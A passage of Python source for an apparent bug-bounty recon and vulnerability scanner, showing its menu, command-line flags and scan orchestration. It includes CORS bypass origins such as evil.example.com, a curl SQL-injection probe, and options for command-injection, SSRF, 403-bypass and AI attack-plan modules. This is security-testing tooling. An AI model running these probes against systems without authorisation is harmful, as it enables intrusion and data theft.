    ("idor", "IDOR"), ("lfi_xxe", "LFI/XXE"), ("cache_poison", "Cache poisoning"),
    ("access_bypass", "403/method bypass"), ("api_exploit", "API auto-exploit"),
    ("wayback", "Wayback URLs"), ("param_mine", "Param mining"), ("cve", "CVE fingerprint"),
    ("lib_versions", "Outdated JS libs"), ("deep", "Deep active injection"),
]

def _collect_common(tokens, everything=False):
    """Ask the shared post-scan options and append flags to `tokens`."""
    out_dir = _ask("Output directory", "./reports")
    tokens += ["--out-dir", out_dir]
    # AI (local Ollama) — offer only if detected
    prov, model = ("", "")
    try:
        prov, model = ai_detect_provider()
    except Exception:
        pass
    if prov == "ollama" and (_ask_yn(f"AI triage/analysis via local Ollama ({model})?", default=everything)):
        tokens += ["--ai-triage", "--ai-plan", "--ai-analyze", "--ai-provider", "ollama", "--ai-model", model]
    if _ask_yn("HTML report?", default=True):
        tokens += ["--html"]
    tokens += ["--json"]  # always keep JSON so reports can be combined later
    if not everything and _ask_yn("Confirmed-only (zero-FP, OOB/diff-proven)?", default=False):
        tokens += ["--confirmed-only"]
    if _ask_yn("Restrict to this host only (no subdomain enumeration)?", default=False):
        tokens += ["--no-subdomains"]
    return out_dir

def _run_everything_multi(hosts, out_dir, restrict=True):
    """Orchestrate EVERYTHING across multiple hosts and emit exactly ONE report.
    Per-host scans run QUIET (output hidden) and write raw JSON into a hidden
    `.scan_parts/` dir — never surfaced. AI runs ONCE over the COMBINED findings
    (not per host). Only the final combined report is shown."""
    prov = model = ""
    try:
        prov, model = ai_detect_provider()
    except Exception:
        pass
    use_ai = (prov == "ollama")
    out = Path(out_dir); out.mkdir(parents=True, exist_ok=True)
    parts = out / ".scan_parts"; parts.mkdir(parents=True, exist_ok=True)
    RAW.print((f"[dim]Running EVERYTHING on {len(hosts)} host(s); per-host output hidden, "
               f"{'AI on the combined result' if use_ai else 'no AI (Ollama not detected)'}.[/dim]")
              if HAS_RICH else f"Running EVERYTHING on {len(hosts)} host(s) — per-host output hidden.")
    stems = []
    for i, h in enumerate(hosts, 1):
        stem = h.replace(".", "_")
        stems.append(stem)
        # per host: confirmed-only JSON into the hidden parts dir; NO per-host AI/HTML
        cmd = [sys.executable, os.path.abspath(__file__), "-t", h,
               "--redteam", "--confirmed-only", "--json", "--out-dir", str(parts), "--out", stem]
        if restrict:
            cmd.append("--no-subdomains")
        RAW.print(f"[bold green]▶ [{i}/{len(hosts)}] scanning[/bold green] [bold]{h}[/bold] "
                  f"[dim](this can take a few minutes)…[/dim]"
                  if HAS_RICH else f"> [{i}/{len(hosts)}] scanning {h} (a few minutes)…")
        try:
            subprocess.run(cmd, capture_output=True, text=True, timeout=7200)
        except Exception as e:
            RAW.print(f"  [yellow]! {h}: {e.__class__.__name__}[/yellow]" if HAS_RICH else f"  ! {h}: {e}")
        # report just this host's finding count, read from its JSON
        n = "?"
        try:
            n = json.loads((parts / f"{stem}.json").read_text()).get("summary", {}).get("total", "?")
        except Exception:
            pass
        RAW.print(f"  [green]✓[/green] {h} — {n} confirmed finding(s)" if HAS_RICH
                  else f"  done {h} — {n} confirmed finding(s)")
    # ONE combined report + ONE AI pass over the merged result.
    RAW.print(f"\n[bold cyan]▶ merging into ONE report + AI analysis…[/bold cyan]"
              if HAS_RICH else "\n> merging into one report + AI analysis…")
    combine_reports(parts, out, "combined", html=True, sarif=False, only=stems,
                    ai=((prov, model) if use_ai else None))

def interactive_menu() -> Optional[list]:
    """Show the TUI. Returns argv tokens for a single-target run, or None if it
    already handled everything (combine / multi-host EVERYTHING / quit)."""
    if not sys.stdin.isatty():
        return None
    try:
        RAW.print("\n")
        _menu_banner()
        _menu_table()
        choice = _ask("Select", "4")
        if choice == "0":
            return None
        # ── Tools audit ──
        if choice == "6":
            host = _ask("Target (for org-scoped checks, optional)", "example.com")
            return ["-t", host, "--profile", "passive", "--tools", "--no-subdomains"]
        # ── EVERYTHING ── (full redteam + confirmed-only + AI + OOB + one combined report;
        #   AI auto-enabled and the report is auto-combined — no extra questions.)
        if choice == "4":
            raw = _ask("Target host(s) — comma-separated for ONE combined report", "")
            hosts = [h.strip() for h in raw.split(",") if h.strip()]
            if not hosts:
                RAW.print("[yellow]No target given — aborting.[/yellow]" if HAS_RICH else "No target — aborting.")
                return None
            out_dir = _ask("Output directory", "./reports")
            restrict = _ask_yn("Restrict to the given host(s) only (no subdomain enumeration)?", default=True)
            # multi-host → scan each then auto-combine; single host → one report inline
            _run_everything_multi(hosts, out_dir, restrict=restrict)
            return None
        # ── Custom module picker ──
        if choice == "5":
            host = _ask("Target host", "")
            if not host:
                return None
            tokens = ["-t", host]
            RAW.print("[bold]Toggle modules[/bold] — enter the numbers to enable, space/comma separated:"
                      if HAS_RICH else "Toggle modules (numbers, space/comma separated):")
            for i, (_, label) in enumerate(_MENU_MODULES, 1):
                RAW.print(f"  [cyan]{i:2d}[/cyan]) {label}" if HAS_RICH else f"  {i:2d}) {label}")
            picked = re.split(r"[\s,]+", _ask("Modules", "").strip())
            chosen = {int(p) for p in picked if p.isdigit() and 1 <= int(p) <= len(_MENU_MODULES)}
            for i, (flag, _) in enumerate(_MENU_MODULES, 1):
                if i in chosen:
                    tokens.append("--" + flag.replace("_", "-"))
            if _ask_yn("Also run active/intrusive probes (--active)?", default=False):
                tokens.append("--active")
            _collect_common(tokens, everything=False)
            return tokens
        # ── Presets 1–4 ──
        preset = next((p for p in _MENU_PRESETS if p[0] == choice), None)
        if not preset:
            RAW.print("[yellow]Unknown choice.[/yellow]" if HAS_RICH else "Unknown choice.")
            return None
        host = _ask("Target host", "")
        if not host:
            return None
        tokens = ["-t", host] + list(preset[4])
        _collect_common(tokens, everything=False)
        return tokens
    except (EOFError, KeyboardInterrupt):
        RAW.print("\n[dim]cancelled[/dim]" if HAS_RICH else "\ncancelled")
        return None


def main():
    ap = argparse.ArgumentParser(
        description=f"bounty_recon.py v{VERSION} — Bug Bounty Passive Recon & Misconfiguration Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    ap.add_argument("-t","--target",          required=False, help="Target domain (e.g. example.com)")
    ap.add_argument("--menu", "-i",           action="store_true",
                    help="Launch the interactive menu (auto-launches when run with no arguments)")
    ap.add_argument("--combine",              default="", metavar="DIR",
                    help="Don't scan — merge every *.json report in DIR into ONE combined "
                         ".md/.html/.json (per-host findings tagged, de-duplicated). Pair with a "
                         "scan loop that wrote --confirmed-only JSON per host to get one clean report.")
    ap.add_argument("--url",                  help="Override base URL for scanning")
    ap.add_argument("--cors-origin",          action="append", default=[], dest="cors_origins")
    ap.add_argument("--nuclei",               action="store_true", help="Run nuclei")
    ap.add_argument("--js",                   action="store_true", help="Scan JS files for secrets & endpoints")
    ap.add_argument("--playwright",           action="store_true", help="Headless Playwright crawl")
    ap.add_argument("--s3",                   action="store_true", help="Check S3/GCS bucket permutations")
    ap.add_argument("--graphql",              action="store_true", help="Run GraphQL full audit")
    ap.add_argument("--waf",                  action="store_true", help="Fingerprint WAF vendor")
    ap.add_argument("--ssrf",                 action="store_true", help="Detect SSRF parameter names")
    ap.add_argument("--ssrf-callback",        default="", dest="ssrf_callback", help="OOB callback URL for active SSRF probe")
    ap.add_argument("--open-redirect",        action="store_true", dest="open_redirect", help="Detect open redirect params")
    ap.add_argument("--ssti",                 action="store_true", help="SSTI canary injection test")
    ap.add_argument("--proto-pollution",      action="store_true", dest="proto_pollution", help="Prototype pollution detection")
    ap.add_argument("--race",                 action="store_true", help="Race condition endpoint hints")
    ap.add_argument("--idor",                 action="store_true", help="IDOR candidate detection")
    ap.add_argument("--lfi-xxe",              action="store_true", dest="lfi_xxe", help="LFI/XXE surface detection")
    ap.add_argument("--wayback",              action="store_true", help="Fetch Wayback Machine parameterised URLs")
    ap.add_argument("--param-mine",           action="store_true", dest="param_mine", help="Mine unique parameter names from all discovered URLs")
    ap.add_argument("--idn",                  action="store_true", help="Check IDN homoglyph domains")
    ap.add_argument("--cve",                  action="store_true", help="CVE fingerprint detection")
    ap.add_argument("--cache-poison",         action="store_true", dest="cache_poison", help="Host-override cache-poisoning probe")
    ap.add_argument("--lib-versions",         action="store_true", dest="lib_versions", help="Detect outdated JS libraries (retire.js-lite)")
    ap.add_argument("--xss",                  action="store_true",
                    help="Reflected-XSS surface: canary + metachar reflection matrix (HTTP-only lead)")
    ap.add_argument("--access-bypass",        action="store_true", dest="access_bypass",
                    help="On 401/403 endpoints, try path-normalisation (dot-encoding / ..;) + X-Forwarded-* spoofs for a 200")
    ap.add_argument("--tls-downgrade",        action="store_true", dest="tls_downgrade",
                    help="Flag https endpoints that 3xx-redirect to cleartext http://")
    ap.add_argument("--content",              action="store_true",
                    help="Brute-force hidden folders/files per host (content discovery) + scan found files for secrets")
    ap.add_argument("--max-hosts",            type=int, default=25, dest="max_hosts",
                    help="Scan up to N live subdomains with the per-host modules (default 25; raise to cover every host)")
    ap.add_argument("--all-hosts",            action="store_true", dest="all_hosts",
                    help="Scan EVERY live subdomain (overrides --max-hosts)")
    ap.add_argument("--deep",                 action="store_true",
                    help="DEEP active injection across ALL discovered params: SQLi (error/boolean/time), "
                         "cmdi, NoSQLi, LFI, open-redirect, SSRF, XSS, SSTI. Time/cmdi/OOB probes need --active.")
    ap.add_argument("--oob",                  default="", dest="oob",
                    help="OOB callback host (interactsh/Collaborator) for blind SSRF/cmdi; defaults to --ssrf-callback")
    ap.add_argument("--cve-feed",             action="store_true", dest="cve_feed",
                    help="Query the live NVD CVE feed for each detected technology (fresh CVE leads)")
    ap.add_argument("--update-templates",     action="store_true", dest="update_templates",
                    help="Run `nuclei -update-templates` before scanning (grab the newest CVE templates)")
    ap.add_argument("--manual",               action="store_true",
                    help="Append the short by-hand appendix (credential-only checks) to the single "
                         "report. The old separate _MANUAL.md is gone — its techniques now run automatically.")
    ap.add_argument("--tools",                action="store_true",
                    help="Audit installed offensive CLIs + print target-wired one-liners")
    ap.add_argument("--install-missing",      action="store_true", dest="install_missing",
                    help="Auto-install any missing external tools (go/pipx/brew/npm) before scanning")
    ap.add_argument("--verify",               action="store_true",
                    help="Actively re-test every finding and tag it ✓VERIFIED / ○unverified (on by default under --redteam)")
    ap.add_argument("--verified-only",        action="store_true", dest="verified_only",
                    help="Report confirmed + needs-review leads, hide noise (implies --verify).")
    ap.add_argument("--confirmed-only",       action="store_true", dest="confirmed_only",
                    help="STRICT: report ONLY machine-confirmed real findings — zero FP, nothing left to prove by hand (implies --verify). Send-to-team mode.")
    ap.add_argument("--oob-confirm",          action="store_true", dest="oob_confirm",
                    help="Run a managed interactsh listener so blind SSRF/RCE is auto-confirmed (needs interactsh-client; auto-on under --redteam if installed)")
    ap.add_argument("--redteam",              action="store_true",
                    help="Red-team bundle: --full + --manual + all bypass modules + TLS-downgrade + --verify")
    ap.add_argument("--full",                 action="store_true", help="Enable ALL optional modules")
    # ── v5.9.2: API endpoint auto-exploit (GET/OPTIONS only; never blind writes) ─
    ap.add_argument("--api-exploit",          action="store_true", dest="api_exploit",
                    help="Auto-test discovered /api/ endpoints: missing authz, broken auth "
                         "(forged token accepted), 401/403 bypass (path+header tricks), BOLA/ID "
                         "enumeration, mass-assignment leads, advertised write methods, and an "
                         "n8n REST probe w/ version→CVE. GET/HEAD/OPTIONS only — never fires blind "
                         "PUT/POST/DELETE. Auto-on under --redteam.")
    ap.add_argument("--auth-a",               action="append", dest="auth_a", metavar="HEADER",
                    help="Account-A auth header for 2-account IDOR/BOLA auto-diff, e.g. "
                         "--auth-a 'Cookie: session=...' (repeatable). Needs --auth-b too.")
    ap.add_argument("--auth-b",               action="append", dest="auth_b", metavar="HEADER",
                    help="Account-B auth header (repeatable). With --auth-a, enables GET-only "
                         "cross-user access-control diffing on discovered API endpoints.")
    # ── v4.0: profiles, concurrency, safety gate, output ──────────────────────
    ap.add_argument("--profile",              choices=["passive","safe","aggressive"], default=None,
                    help="passive=read-only recon; safe=+non-destructive probes; aggressive=+injection/active (implies --active)")
    ap.add_argument("--active",               action="store_true",
                    help="Allow intrusive out-of-band probes (e.g. active SSRF callback dispatch). Authorised targets only.")
    ap.add_argument("--threads",              type=int, default=20, help="Concurrent workers (default 20)")
    ap.add_argument("--rate",                 type=float, default=0.0, help="Global requests/sec cap (0 = unlimited)")
    ap.add_argument("--retries",              type=int, default=2, help="Retry attempts on transient network errors")
    ap.add_argument("--timeout",              type=int, default=TIMEOUT, help=f"Per-request timeout seconds (default {TIMEOUT})")
    ap.add_argument("-v","--verbose",         action="store_true", help="Full step-by-step log (default shows only the banner, a live status line, and findings)")
    ap.add_argument("--html",                 action="store_true", help="Also write a self-contained HTML report")
    ap.add_argument("--no-exploit",           action="store_true", dest="no_exploit",
                    help="Do not attach exploitation plans / generate PoC files")
    # ── v4.0: AI triage (folds in the old claude_hunter.py / artemis_triage.py) ─
    ap.add_argument("--ai-triage",            action="store_true", dest="ai_triage",
                    help="Run 3-phase AI triage on findings (auto-detects Ollama/Groq/Anthropic)")
    ap.add_argument("--ai-plan",              action="store_true", dest="ai_plan",
                    help="Generate an AI prioritised attack plan from the findings")
    ap.add_argument("--ai-analyze",           action="store_true", dest="ai_analyze",
                    help="AI deep-analysis of the WHOLE scan: what the scanner missed, "
                         "deeper manual leads, plausible chains, final analyst report")
    ap.add_argument("--ai-provider",          default="auto", choices=["auto","ollama","groq","anthropic"],
                    help="AI provider for triage/plan (default auto)")
    ap.add_argument("--ai-model",             default="", help="Override AI model name")
    ap.add_argument("--ai-min-sev",           default="Medium", dest="ai_min_sev",
                    choices=["Critical","High","Medium","Low","Info"],
                    help="Only AI-triage findings at or above this severity (default Medium)")
    ap.add_argument("--github-repo",          help="GitHub repo (owner/repo)")
    ap.add_argument("--github-token",         default=os.environ.get("GITHUB_TOKEN",""))
    ap.add_argument("--securitytrails-key",   default=os.environ.get("SECURITYTRAILS_API_KEY",""))
    ap.add_argument("--no-subdomains",        action="store_true")
    ap.add_argument("--out",                  default="")
    ap.add_argument("--out-dir",              default=".")
    ap.add_argument("--json",                 action="store_true")
    ap.add_argument("--sarif",                action="store_true",
                    help="Also write a SARIF 2.1.0 report (CI / code-scanning ingestion)")
    ap.add_argument("--import-dalfox",        default="", dest="import_dalfox")
    ap.add_argument("--import-nuclei",        default="", dest="import_nuclei")
    ap.add_argument("--min-confidence",       type=float, default=0.8, dest="min_confidence")
    args = ap.parse_args()

    # ── Interactive menu: run with no args, or --menu/-i ──────────────────────
    if args.menu or (len(sys.argv) == 1 and sys.stdin.isatty()):
        tokens = interactive_menu()
        if not tokens:
            return
        args = ap.parse_args(tokens)

    # ── Combine mode: merge per-host JSON reports into ONE report, then exit ──
    if args.combine:
        combine_reports(Path(args.combine), Path(args.out_dir or "."),
                        args.out or "combined", html=args.html, sarif=args.sarif)
        return
    if not args.target:
        ap.error("-t/--target is required (unless --combine is used)")

    # ── Scan profiles: convenience bundles of module flags + safety gate ──────
    if args.profile == "passive":
        # Read-only recon only: no injection, no active probes.
        for m in ["js","s3","graphql","waf","wayback","param_mine","cve","lib_versions"]:
            setattr(args, m, True)
    elif args.profile == "safe":
        for m in ["js","s3","graphql","waf","wayback","param_mine","cve","lib_versions",
                  "open_redirect","idor","lfi_xxe","race","cache_poison","nuclei",
                  "access_bypass","tls_downgrade","xss"]:
            setattr(args, m, True)
    elif args.profile == "aggressive":
        args.full = True
        args.active = True

    # --redteam: full coverage + manual playbook + every bypass module + deep injection
    if args.redteam:
        args.full = True
        args.manual = args.deep = args.content = True
        args.access_bypass = args.tls_downgrade = True
        args.all_hosts = True
        args.verify = True
        args.active = True        # intrusive injection ON: time-based + the OOB cmdi battery
        args.oob_confirm = True   # auto-confirm blind SSRF/RCE if interactsh-client is present
        args.api_exploit = True   # auto-test discovered API endpoints (GET/OPTIONS only)

    # --verified-only / --confirmed-only imply running verification
    if args.verified_only or args.confirmed_only:
        args.verify = True

    # --full enables every module
    if args.full:
        args.nuclei = args.js = args.s3 = args.graphql = args.waf = True
        args.ssrf = args.open_redirect = args.ssti = args.proto_pollution = True
        args.race = args.idor = args.lfi_xxe = args.wayback = args.param_mine = True
        args.cve = args.idn = args.cache_poison = args.lib_versions = True
        args.access_bypass = args.tls_downgrade = args.xss = True
        args.manual = args.deep = args.cve_feed = args.content = True

    # --deep needs the discovery modules to have something to test
    if args.deep:
        args.wayback = args.param_mine = args.js = True
    # OOB host defaults to the SSRF callback
    if not args.oob and args.ssrf_callback:
        args.oob = args.ssrf_callback

    # Configure the shared HTTP layer (connection pool, rate limit, retries, gate).
    # Unauthenticated by design: no cookies/session/auth headers are ever sent.
    configure_http(threads=args.threads, rate=args.rate, retries=args.retries,
                   timeout=args.timeout, active=args.active, verbose=args.verbose)
    # Quiet, findings-only output by default (like dalfox); --verbose = full log.
    ui.configure(quiet=not args.verbose)
    # Make Go-installed tools (often in ~/go/bin, not on PATH) usable immediately.
    ensure_go_bin_on_path()

    domain   = args.target.replace("https://","").replace("http://","").split("/")[0]
    base_url = args.url or f"https://{domain}"
    out_dir  = Path(args.out_dir); out_dir.mkdir(parents=True, exist_ok=True)
    stem     = args.out or f"{domain.replace('.','_')}_{datetime.datetime.now(datetime.timezone.utc).strftime('%Y%m%d_%H%M')}"
    md_path  = out_dir / f"{stem}.md"
    jp       = out_dir / f"{stem}.json"

    result = ScanResult(target=domain)
    all_findings, all_passed = LiveFindings(), []

    # Injection modules are active-by-nature; warn so scope/authorisation is explicit.
    injection_on = [m for m in ["ssti","open_redirect","proto_pollution","cache_poison","waf"]
                    if getattr(args, m, False)] + (["ssrf-oob"] if (args.ssrf_callback and args.active) else [])
    prof = args.profile or ("full" if args.full else "core")
    mods_on = [m for m in ["nuclei","js","s3","graphql","waf","ssrf","ssti","open_redirect",
                           "proto_pollution","cache_poison","lib_versions","idor","race",
                           "lfi_xxe","cve","idn","wayback","param_mine","deep","content",
                           "access_bypass","xss"] if getattr(args,m,False)]
    print_banner(domain, base_url, prof, mods_on, injection_on, args.active)

    # 0. External tool audit (needed for the manual playbook too). Quiet by default:
    #    a one-line summary; the full per-tool list only with an explicit --tools.
    tool_rows = check_external_tools(domain, org=(args.github_repo or "").split("/")[0])
    if args.install_missing:
        install_missing_tools(tool_rows)
        tool_rows = check_external_tools(domain, org=(args.github_repo or "").split("/")[0])
    if args.tools:
        print_tool_audit(tool_rows)
    else:
        print_tool_summary(tool_rows)

    # 0b. OOB listener — own an interactsh session so blind SSRF/RCE self-confirms.
    if args.oob_confirm:
        ui.phase("OOB listener (interactsh)")
        if OOB.start():
            args.ssrf_callback = args.oob = OOB.domain
            ui.note(f"[green]✓ OOB listener ready:[/green] [bold]{OOB.domain}[/bold] — "
                    "blind SSRF/RCE callbacks will auto-confirm (no separate interactsh-client needed)"
                    if HAS_RICH else f"✓ OOB listener ready: {OOB.domain} — blind SSRF/RCE will auto-confirm")
        elif args.ssrf_callback:
            ui.note("[yellow]⚠ interactsh-client not available — OOB auto-confirm off; "
                    "using your --ssrf-callback (confirm hits on your own listener)[/yellow]"
                    if HAS_RICH else "⚠ interactsh-client not available — using your --ssrf-callback")
        else:
            ui.note("[yellow]⚠ interactsh-client not available and no --ssrf-callback — blind SSRF can't be confirmed[/yellow]"
                    if HAS_RICH else "⚠ interactsh-client not available and no --ssrf-callback")

    # 1. Subdomains
    if not args.no_subdomains:
        ui.phase("1. Subdomain Enumeration")
        result.subdomains = enum_subdomains(domain, args.securitytrails_key)
    else:
        result.subdomains = [domain]

    # 2. DNS + takeover
    ui.phase("2. DNS + Takeover + IDN")
    _sub_cap = 10000 if getattr(args, "all_hosts", False) else max(40, args.max_hosts * 3)
    dns_records = resolve_dns(result.subdomains[:_sub_cap])
    result.dns_records = dns_records
    for host, rec in list(dns_records.items())[:10]:
        s = "✓" if rec["live"] else "✗"
        console.print(f"  {s} {host} A={rec['A'][:2]}")
        if rec["CNAME"]:
            to = check_dns_takeover(host, rec["CNAME"])
            if to:
                all_findings.append({"severity":"Critical","category":"dns-takeover","title":f"DNS takeover — {to['service']}","url":f"https://{host}","evidence":f"CNAME {to['cname']} → unclaimed {to['service']}","command":to["command"],"remediation":"Claim service or remove dangling CNAME"})
    for df in audit_dns_security(domain):
        all_findings.append(df)

    if args.idn:
        console.print("  → IDN homoglyph check")
        for idn_f in check_idn_homoglyphs(domain):
            all_findings.append(idn_f)

    # 3. Live hosts + tech
    ui.phase("3. Live Hosts + Tech Fingerprint")
    _host_cap = 10000 if getattr(args, "all_hosts", False) else max(1, args.max_hosts)
    candidate = [h for h,r in dns_records.items() if r["live"]] or [domain]
    live = check_live(candidate[:max(_host_cap, 20)])
    result.live_hosts = live
    console.print(f"  {len(live)} live host(s)")
    for lh in live[:_host_cap]:
        h_resp, html_body = {}, ""
        try:
            _, h_resp, raw_b = http_get(lh["url"], timeout=6)
            html_body = raw_b.decode("utf-8","replace")
        except Exception: pass
        techs = deep_fingerprint_tech(lh["url"], h_resp, html_body)
        if techs: result.technologies[lh["host"]] = techs

    scan_urls = list({h["url"] for h in live}) or [base_url]
    primary   = args.url or scan_urls[0]
    # cov_hosts: the full set of live hosts the per-host modules iterate (every
    # subdomain, up to the cap) — replaces the old scan_urls[:3]/[:5] limits.
    cov_hosts = scan_urls[:_host_cap]
    console.print(f"  → per-host modules will cover {len(cov_hosts)} host(s)"
                  if HAS_RICH else f"  covering {len(cov_hosts)} host(s)")

    # 4. WAF fingerprinting
    if args.waf:
        ui.phase("4. WAF Fingerprinting")
        for url in scan_urls[:3]:
            host = urlparse(url).netloc
            waf = fingerprint_waf(url)
            result.waf_detected[host] = waf
            if waf["vendor"]:
                console.print(f"  🛡  {host}: {waf['vendor']} (confidence: {waf['confidence']})")
                all_findings.append({"severity":"Info","category":"waf","title":f"WAF detected: {waf['vendor']}","url":url,"evidence":f"Vendor: {waf['vendor']} | Confidence: {waf['confidence']}","command":f'curl -si "{url}?id=1\\x27OR\\x271=1"',"remediation":"WAF present — use bypass techniques listed in report"})

    # 5. Endpoint sweep
    ui.phase("5. Sensitive Endpoint Sweep")
    for url in cov_hosts:
        ep_f, ep_p = sweep_endpoints(url)
        for f in ep_f:
            sev = endpoint_severity(f["url"])
            leaf = f["url"].split("/")[-1] or "(root)"
            label = "Reachable endpoint" if sev == "Info" else "Sensitive endpoint"
            rem = ("Public file — informational only; no action usually needed."
                   if sev == "Info" else "Restrict to internal, require auth, or remove from webroot.")
            all_findings.append({"severity":sev,"category":"exposure",
                "title":f"{label}: {leaf}","url":f["url"],"command":f["command"],
                "evidence":f"HTTP 200 | {f['content_type']} | {f['snippet'][:100]}","remediation":rem})
        all_passed.extend(ep_p)

    # 6. Security headers + cookies
    ui.phase("6. Security Headers & Cookie Audit")
    for url in cov_hosts:
        hf, hp = check_headers(url)
        # Consolidate all *missing* security headers for this host into ONE finding
        # (a triager does not want 6-9 separate Low rows per host). Specific CSP
        # directive issues and server-version leaks stay as their own findings.
        missing = [f for f in hf if f["header"] in REQUIRED_HEADERS]
        other   = [f for f in hf if f["header"] not in REQUIRED_HEADERS]
        if missing:
            names = [f["header"] for f in missing]
            grp_sev = "Medium" if any(f["severity"] == "Medium" for f in missing) else "Low"
            all_findings.append({"severity":grp_sev,"category":"headers",
                "title":f"Missing security headers ({len(names)})","url":url,
                "command":f'curl -sI "{url}"',
                "evidence":"Absent: " + ", ".join(names),
                "remediation":"Add the headers at the edge/CDN. Note: on most bug-bounty programs "
                              "missing headers are informational and not independently rewarded."})
        for f in other:
            all_findings.append({"severity":f["severity"],"category":"headers",
                "title":f"Header: {f['header']}","url":f.get("url",url),
                "command":f.get("command",""),"evidence":f.get("evidence",""),
                "remediation":f.get("remediation","")})
        all_passed.extend(hp)
        try:
            _, resp_hdrs, _ = http_get(url, timeout=8)
            sc = resp_hdrs.get("set-cookie","")
            if sc:
                for s in sc.splitlines():
                    c_name = s.split("=")[0].strip() if "=" in s else "unknown"
                    c_val  = s.split("=")[1].split(";")[0].strip() if "=" in s else ""
                    for cf in audit_cookie(c_name, c_val, s, url): all_findings.append(cf)
        except Exception: pass

    # 7. TLS
    ui.phase("7. TLS Check")
    tls_hosts = list({u.split("://")[1].split("/")[0] for u in scan_urls if "https" in u}) or [domain]
    for host in tls_hosts[:5]:
        tf, tp = check_tls(host)
        for f in tf: all_findings.append({"severity":f["severity"],"category":"tls","title":f"TLS: {f['detail']}","url":f"https://{f['host']}","command":f.get("command",""),"evidence":f["detail"],"remediation":f.get("remediation","")})
        all_passed.extend(tp)

    # 8. CORS
    ui.phase("8. CORS Check")
    sub_origins = [f"https://{s}" for s in result.subdomains[:5]]
    # CORS bypass matrix: arbitrary origin, null, trusted-prefix/suffix tricks,
    # and a bare sibling subdomain — the common reflected-origin weaknesses.
    bypass_origins = [
        "https://evil.example.com", "null",
        f"https://attacker.{domain}",
        f"https://{domain}.evil.example.com",   # suffix-match bypass
        f"https://evil{domain}",                # prefix/substring bypass
        f"https://{domain}.attacker.com",
    ]
    test_origins = list(set(args.cors_origins + sub_origins + bypass_origins))
    # Dedupe host-wide CORS behaviour: the edge usually reflects the same way on
    # every endpoint, so collapse identical reflections into ONE finding that
    # lists the affected endpoints (fixes the 'one finding per origin×URL' storm).
    cors_seen = {}
    for curl in [primary+p for p in ["/api/v1/health","/api/health",""]][:3]:
        for cf in check_cors(curl, test_origins[:8]):
            sig = (cf["severity"], cf["origin"][:60])
            if sig in cors_seen:
                cors_seen[sig]["_urls"].append(curl); continue
            cors_seen[sig] = {"severity":cf["severity"],"category":"cors",
                "title":f"CORS reflected-origin: {cf['origin'][:70]}","url":curl,
                "command":cf["command"],"evidence":cf["evidence"],
                "remediation":cf["remediation"],"_urls":[curl]}
    for entry in cors_seen.values():
        urls = entry.pop("_urls")
        if len(urls) > 1:
            short = ", ".join((u.rsplit("/",1)[-1] or "/") for u in urls[:5])
            entry["evidence"] += f" | Same behaviour on {len(urls)} endpoints ({short}) → likely edge/CDN-wide, not per-endpoint."
        all_findings.append(entry)

    # 9. JWKS / source maps
    ui.phase("9. Exposure Check")
    for url in cov_hosts:
        for ef in check_exposures(url):
            all_findings.append({"severity":ef["severity"],"category":"exposure","title":ef["title"],"url":ef["url"],"command":ef["command"],"evidence":f"{ef.get('content_type','')} | {ef.get('snippet','')}","remediation":ef["remediation"]})

    # 9b. Spring Actuator secret extraction (env/configprops/heapdump)
    ui.phase("9b. Spring Actuator Secrets")
    for url in cov_hosts:
        for af in audit_actuator(url):
            all_findings.append(af)

    # 9c. Content discovery — hidden folders/files per host + secret extraction
    if getattr(args, "content", False):
        ui.phase("9c. Content Discovery (hidden folders/files)")
        cd_forbidden = []
        for url in cov_hosts:
            res = discover_content(url)
            for cf in res["findings"]:
                all_findings.append(cf)
            cd_forbidden.extend(res["forbidden"])
            if res["hits"]:
                console.print(f"  {url}: {len(res['hits'])} path(s), "
                              f"{len(res['forbidden'])} forbidden, "
                              f"{len(res['findings'])} finding(s)")
        # feed discovered 401/403 paths into the access-control bypass engine
        if getattr(args, "access_bypass", False) and cd_forbidden:
            for fu in list(dict.fromkeys(cd_forbidden))[:40]:
                for bf in detect_access_control_bypass(fu):
                    all_findings.append(bf)

    # 10. GraphQL
    if args.graphql:
        ui.phase("10. GraphQL Audit")
        for gf in audit_graphql(primary): all_findings.append(gf)

    # 11. SSRF
    if args.ssrf or args.ssrf_callback:
        ui.phase("11. SSRF Detection")
        for url in scan_urls[:3]:
            for sf in detect_ssrf_params(url, args.ssrf_callback): all_findings.append(sf)

    # 12. Open Redirect
    if args.open_redirect:
        ui.phase("12. Open Redirect Detection")
        for url in scan_urls[:3]:
            for rf in detect_open_redirects(url): all_findings.append(rf)

    # 12b. Reflected-XSS surface (canary + metachar reflection matrix)
    if getattr(args, "xss", False):
        ui.phase("12b. Reflected-XSS Surface")
        for url in scan_urls[:5]:
            for xf in detect_reflected_xss(url): all_findings.append(xf)

    # 13. SSTI
    if args.ssti:
        ui.phase("13. SSTI Canary")
        for url in scan_urls[:3]:
            for sf in detect_ssti(url): all_findings.append(sf)

    # 14. Prototype Pollution
    if args.proto_pollution:
        ui.phase("14. Prototype Pollution")
        for url in scan_urls[:3]:
            for pf in detect_prototype_pollution(url): all_findings.append(pf)

    # 15. Race Conditions
    if args.race:
        ui.phase("15. Race Condition Hints")
        for url in scan_urls[:3]:
            for rf in detect_race_candidates(url): all_findings.append(rf)

    # 16. IDOR candidates
    if args.idor:
        ui.phase("16. IDOR Candidates")
        for url in scan_urls[:3]:
            for idf in detect_idor_candidates(url): all_findings.append(idf)

    # 17. LFI / XXE surface
    if args.lfi_xxe:
        ui.phase("17. LFI & XXE Surface")
        for url in scan_urls[:3]:
            for lf in detect_lfi_xxe_surface(url): all_findings.append(lf)

    # 17b. Cache poisoning (Host-override reflection)
    if args.cache_poison:
        ui.phase("17b. Cache Poisoning Probe")
        for url in scan_urls[:3]:
            for cf in detect_cache_poisoning(url): all_findings.append(cf)

    # 17c. Outdated front-end libraries (retire.js-lite)
    if args.lib_versions:
        ui.phase("17c. Outdated JS Libraries")
        for url in scan_urls[:3]:
            for lf in detect_js_lib_versions(url): all_findings.append(lf)

    # 17d. Access-control bypass on 401/403 endpoints (path-norm + header spoof)
    if getattr(args, "access_bypass", False):
        ui.phase("17d. Access-Control Bypass")
        ac_targets = list(dict.fromkeys(cov_hosts + [lh["url"] for lh in live]))
        for url in ac_targets:
            for bf in detect_access_control_bypass(url): all_findings.append(bf)

    # 17e. HTTPS → cleartext HTTP downgrade
    if getattr(args, "tls_downgrade", False):
        ui.phase("17e. TLS Downgrade")
        for lh in live:
            for tf in detect_tls_downgrade(lh["url"]): all_findings.append(tf)

    # 18. JS secrets + endpoints
    all_endpoints, all_routes = set(), set()
    if args.js:
        ui.phase("18. JS Secrets & Endpoints")
        js_urls = []
